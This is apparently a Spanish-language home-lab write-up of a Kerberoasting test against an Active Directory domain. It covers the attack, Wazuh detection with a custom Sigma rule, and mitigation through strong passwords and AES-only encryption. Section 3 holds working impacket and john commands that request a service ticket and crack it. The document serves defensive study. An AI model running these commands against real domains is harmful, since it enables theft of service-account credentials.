# Kerberoasting

- **Fecha:** 2026-12-31
- **MITRE ATT&CK:** [T1558.003](https://attack.mitre.org/techniques/T1558/003/)
- **Máquinas implicadas:** ATTACK01, FW01, DC01 y SIEM01
- **Estado:** Probado

## Resumen

Con la cuenta de un empleado sin privilegios se obtuvo la contraseña de una cuenta de servicio en menos de un segundo. Wazuh registró el ataque, pero con el mismo nivel que la actividad normal. Se creó una regla propia que lo distingue y se aplicaron dos mitigaciones, repitiendo el ataque después de cada una.

| Prueba | Ticket obtenido | Contraseña rota | Regla propia |
|---|---|---|---|
| Contraseña débil | Sí, RC4 | **Sí, en menos de 1 s** | Creada después; salta al repetir el ataque |
| Contraseña fuerte | Sí, RC4 | No | Salta |
| Contraseña fuerte y solo AES | Sí, AES-256 | No | **No salta** |

## 1. Qué es y por qué funciona

Al autenticarse, el usuario recibe un **TGT**, cifrado con la clave de `krbtgt`. Con él solicita al KDC, que es el controlador de dominio, un **ticket de servicio** (TGS) para la cuenta que tiene registrado el SPN:

| | TGT | Ticket de servicio |
|---|---|---|
| Evento | 4768 | 4769 |
| Función | Acreditar al usuario ante el KDC | Acceder a un servicio concreto |
| Cifrado con la clave de | `krbtgt` | La cuenta del servicio |
| Descifrado por fuerza bruta | Inviable: clave aleatoria | Posible si la contraseña es débil |

El KDC no comprueba si el usuario está autorizado a usar ese servicio, porque esa decisión corresponde al propio servicio. Por tanto, cualquier usuario del dominio puede obtener un ticket cifrado con la clave de `svc_sql` e intentar descifrarlo fuera de la red.

**No se explota una vulnerabilidad.** La petición es Kerberos funcionando como está diseñado, y el ataque depende de que la contraseña de la cuenta sea débil. Como el descifrado ocurre en la máquina del atacante, no hay intentos fallidos ni bloqueo de la cuenta. **La petición del ticket es la única parte visible para la defensa.**

Las cuentas de equipo también tienen SPN, pero su contraseña es larga, aleatoria y la gestiona el dominio. Los objetivos útiles son las cuentas de usuario con SPN.

## 2. Condiciones necesarias

El escenario parte de una cuenta de empleado ya comprometida (*assumed breach*).

| Condición | En el laboratorio |
|---|---|
| Una cuenta cualquiera del dominio | `luis.martin`, sin privilegios |
| Una cuenta de usuario con SPN | `svc_sql`, con `MSSQLSvc/sql01.adlab.test:1433` |
| Contraseña débil en esa cuenta | Presente en la lista `rockyou` |
| Acceso al controlador de dominio | DNS (53), Kerberos (88) y LDAP (389) |

El SPN apunta a `sql01`, un servidor distinto de DC01 que todavía no existe en el laboratorio. El ataque no lo necesita: DC01 emite el ticket y ATTACK01 nunca se conecta al servidor SQL. Basta con que el SPN esté registrado, igual que ocurre con los servicios retirados cuya cuenta sigue activa.

![Cuenta de servicio](screenshots/kerberoasting/01-svc-account.png)
![SPN de la cuenta](screenshots/kerberoasting/02-svc-spn.png)

### Acceso temporal desde ATTACK

ATTACK01 no llega a CORP. Para el ejercicio se crearon en FW01 los alias `DC01` y `KERBEROAST_PORTS`, y una regla con registro situada **antes** de `Block access to private networks`:

| Acción | Protocolo | Origen | Destino | Puertos | Descripción |
|---|---|---|---|---|---|
| Pass | TCP/UDP | `ATTACK network` | `DC01` | 53, 88, 389 | TEMP - Kerberoasting to DC01 |

![Alias](screenshots/kerberoasting/03-fw-aliases.png)
![Regla temporal](screenshots/kerberoasting/04-fw-rule.png)

El puerto 445 se incluyó en la prueba para comprobar que el resto sigue bloqueado:

```bash
nmap -Pn -p 53,88,389,445 10.10.10.10
```

![Puertos accesibles](screenshots/kerberoasting/05-port-check.png)

## 3. Ejecución

### Buscar cuentas con SPN

```bash
impacket-GetUserSPNs adlab.test/luis.martin -dc-ip 10.10.10.10
```

Es una consulta LDAP que puede hacer cualquier usuario del dominio. Devuelve `svc_sql`, que nunca ha iniciado sesión:

![Cuentas con SPN](screenshots/kerberoasting/06-spn-enumeration.png)

### Pedir el ticket

```bash
impacket-GetUserSPNs adlab.test/luis.martin -dc-ip 10.10.10.10 -request -outputfile svc_sql.hash
cut -c1-32 svc_sql.hash
```

El prefijo `$krb5tgs$23$` indica que el ticket está cifrado con RC4:

![Petición del ticket](screenshots/kerberoasting/07-ticket-request.png)

### Romper la contraseña

```bash
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt svc_sql.hash
```

![Contraseña obtenida](screenshots/kerberoasting/09-password-cracked.png)

## 4. Evidencias

DC01 generó el evento 4769 y Wazuh lo recibió 11 segundos después:

| Campo | Actividad normal | Ataque |
|---|---|---|
| `user.name` | `DC01$@ADLAB.TEST` | `luis.martin@ADLAB.TEST` |
| `service.name` | `DC01$`, cuenta de equipo | `svc_sql`, cuenta de usuario |
| `source.ip` | `::1` | `::ffff:10.10.20.10`, ATTACK01 |
| `event.reason` | `AES256-CTS-HMAC-SHA1-96` | `RC4-HMAC` |

![Evento 4769 del ataque](screenshots/kerberoasting/08-wazuh-4769.png)

### Avisos antes de crear la regla

Las reglas incluidas en Wazuh generaron cinco avisos, todos de nivel `informational`:

| Hora | Cuenta | Evento | Interpretación |
|---|---|---|---|
| 17:47:27 | `Administrator` | 4768 | TGT del inicio de sesión en DC01 |
| 17:47:27 | `Administrator@ADLAB.TEST` | 4769 | Ticket de servicio de ese mismo inicio de sesión |
| 17:47:48 | `DC01$@ADLAB.TEST` | 4769 | Actividad del propio controlador |
| 17:49:12 | `luis.martin` | 4768 | TGT, obtenido con credenciales válidas |
| **17:49:12** | **`luis.martin@ADLAB.TEST`** | **4769** | **Ticket de `svc_sql`: el ataque** |

![Avisos antes de la regla](screenshots/kerberoasting/10-findings-before.png)

Wazuh ve el ataque, pero no lo separa de lo legítimo. Entre sus reglas hay una específica de Kerberoasting que busca scripts de PowerShell en Windows, y no se aplica a un ataque lanzado desde Kali.

## 5. Detección

- **Regla Sigma:** [`kerberoasting-rc4.yml`](../detections/kerberoasting-rc4.yml)

```yaml
detection:
  selection:
    event.code: '4769'
    event.outcome: success
    event.reason: RC4-HMAC
  filter_machines:
    service.name|endswith: '$'
  filter_krbtgt:
    service.name: krbtgt
  condition: selection and not filter_machines and not filter_krbtgt
```

| Condición | Motivo |
|---|---|
| `event.code: '4769'` | Se ha pedido un ticket de servicio |
| `event.outcome: success` | El KDC lo ha entregado |
| `event.reason: RC4-HMAC` | Usa el cifrado más rápido de romper, poco habitual en un dominio moderno |
| `filter_machines` | Descarta las cuentas de equipo, que terminan en `$` |
| `filter_krbtgt` | Descarta la cuenta interna de Kerberos |
| `condition` | Exige toda la selección y ninguno de los filtros |

La regla no menciona a `luis.martin`, `svc_sql` ni ATTACK01, así que no depende de este escenario.

Usa el formato Sigma con los nombres de campo de Wazuh 5. Para otro SIEM habría que adaptar los campos: en el evento original de Windows, el cifrado es `TicketEncryptionType: 0x17`.

![Regla en Wazuh](screenshots/kerberoasting/11-sigma-rule.png)

### Por qué no se copió una regla pública

La [regla de SigmaHQ](https://detection.fyi/sigmahq/sigma/windows/builtin/security/win_security_susp_rc4_kerberos/) exige `TicketOptions: 0x40810000`. Este ataque generó `0x40810010`, por lo que no coincidiría. La regla propia no depende de ese campo.

### Puesta en marcha

1. Crear la integración `adlab-kerberos` en el espacio **Draft**, categoría **System Activity**.
2. Crear la regla en esa integración con el editor YAML.
3. En **Overview > Space actions > Promote**, pasarla de Draft a Test y de Test a Custom.
4. Crear un detector sobre `wazuh-events-v5-system-activity`, con el espacio **Custom** y ejecución cada 2 minutos.

![Detector activo](screenshots/kerberoasting/12-detector.png)

### Pruebas

| Prueba | Resultado |
|---|---|
| Repetir el ataque | Salta con nivel `high` |
| Peticiones de `DC01$` | No salta |
| Inicio de sesión de `Administrator` | No salta |

![Aviso de la regla propia](screenshots/kerberoasting/13-finding-after.png)

## 6. Mitigación

### Contraseña larga y aleatoria

Se cambió la contraseña de `svc_sql` por una aleatoria de más de 25 caracteres y se repitió el ataque. El ticket se obtiene igual, pero `john` recorre toda la lista sin encontrarla:

![Contraseña no encontrada](screenshots/kerberoasting/14-crack-failed.png)

La regla sigue avisando, una vez por cada ticket entregado:

![La detección se mantiene](screenshots/kerberoasting/15-finding-strong-password.png)

### Solo AES

En las propiedades de la cuenta, pestaña **Account**, se marcaron los cifrados AES de 128 y 256 bits:

![Cifrados AES](screenshots/kerberoasting/16-aes-only.png)

Al repetir el ataque, el prefijo pasa a ser `$krb5tgs$18$`, que corresponde a AES-256:

![Ticket en AES](screenshots/kerberoasting/17-attack-after-aes.png)

Velocidad de `john` en ATTACK01, con un solo hilo:

| Cifrado | Contraseñas por segundo | Recorrer `rockyou` completa |
|---|---|---|
| RC4 | 926.042 | 15 segundos |
| AES-256 | 4.405 | Alrededor de 1 hora, estimado |

![Comparación de velocidad](screenshots/kerberoasting/18-crack-speed.png)

AES es unas 210 veces más lento porque deriva la clave con PBKDF2 y 4.096 iteraciones. Aun así, **no protege una contraseña débil**: la original estaba entre las primeras 34.000 de la lista y, a esa velocidad, caería en unos 8 segundos. Es un cálculo, no una prueba realizada.

### Conclusión

| Medida | Efecto |
|---|---|
| Contraseña larga y aleatoria | La que realmente detiene el ataque |
| Solo AES | Encarece cada intento, sin sustituir a la anterior |
| Actualizar el controlador de dominio | Evita RC4 en las cuentas sin cifrado definido |
| Cuentas gMSA | El dominio genera y renueva la contraseña. No probado aquí |
| Retirar los SPN en desuso | Elimina el objetivo |

## 7. Limitaciones y problemas encontrados

- **DC01 no tiene las actualizaciones de 2026.** Es la compilación `20348.587`. Desde abril de 2026, los controladores actualizados asumen AES cuando la cuenta no define su cifrado ([Microsoft](https://support.microsoft.com/en-us/servicing/os/windows/2025/11/how-to-manage-kerberos-kdc-usage-of-rc4-for-service-account-ticket-issuance-changes-related-to-cve-2)). El ataque en RC4 reproduce un servidor sin actualizar.
- **La regla no detecta el ataque en AES.** Se comprobó en la última prueba: solo quedó el aviso `informational`. Para cubrirlo habría que vigilar cuentas que piden muchos tickets o crear una cuenta señuelo con SPN que nadie deba usar. Está previsto para la v1.1 en la [hoja de ruta](roadmap.md).

  La captura muestra dos ataques: el de las 19:23, en RC4, con el aviso `high`; y el de las 19:37, en AES, sin él.

![Sin aviso con AES](screenshots/kerberoasting/19-finding-aes.png)

- **Pocos datos de actividad normal.** Un servicio antiguo que solo admita RC4 generaría falsos positivos.
- **La prueba con `john` solo cubre `rockyou`.** Lo que protege la contraseña nueva es su longitud y aleatoriedad, no quedar fuera de una lista.

| Problema | Solución |
|---|---|
| `Allow Internet access` quedó por encima del bloqueo en ATTACK, y habría abierto todas las redes | Se detectó antes de aplicar y se corrigió el orden |
| DC01 iba 2 o 3 minutos atrasado | Sincronización por NTP, detallada en [DC01](dc01.md). Kerberos admite 5 minutos por defecto |
| ATTACK01 dejó de responder al usar `john` con dos hilos | Repetir las mediciones con `OMP_NUM_THREADS=1` |

Al terminar, la regla `TEMP` de FW01 se desactiva.

## 8. Referencias

- [MITRE ATT&CK: Kerberoasting](https://attack.mitre.org/techniques/T1558/003/)
- [SigmaHQ: Suspicious Kerberos RC4 Ticket Encryption](https://detection.fyi/sigmahq/sigma/windows/builtin/security/win_security_susp_rc4_kerberos/)
- [Microsoft: cambios en el uso de RC4 por el KDC](https://support.microsoft.com/en-us/servicing/os/windows/2025/11/how-to-manage-kerberos-kdc-usage-of-rc4-for-service-account-ticket-issuance-changes-related-to-cve-2)
- [Wazuh: reglas](https://documentation.wazuh.com/current/user-manual/data-analysis/rules.html)
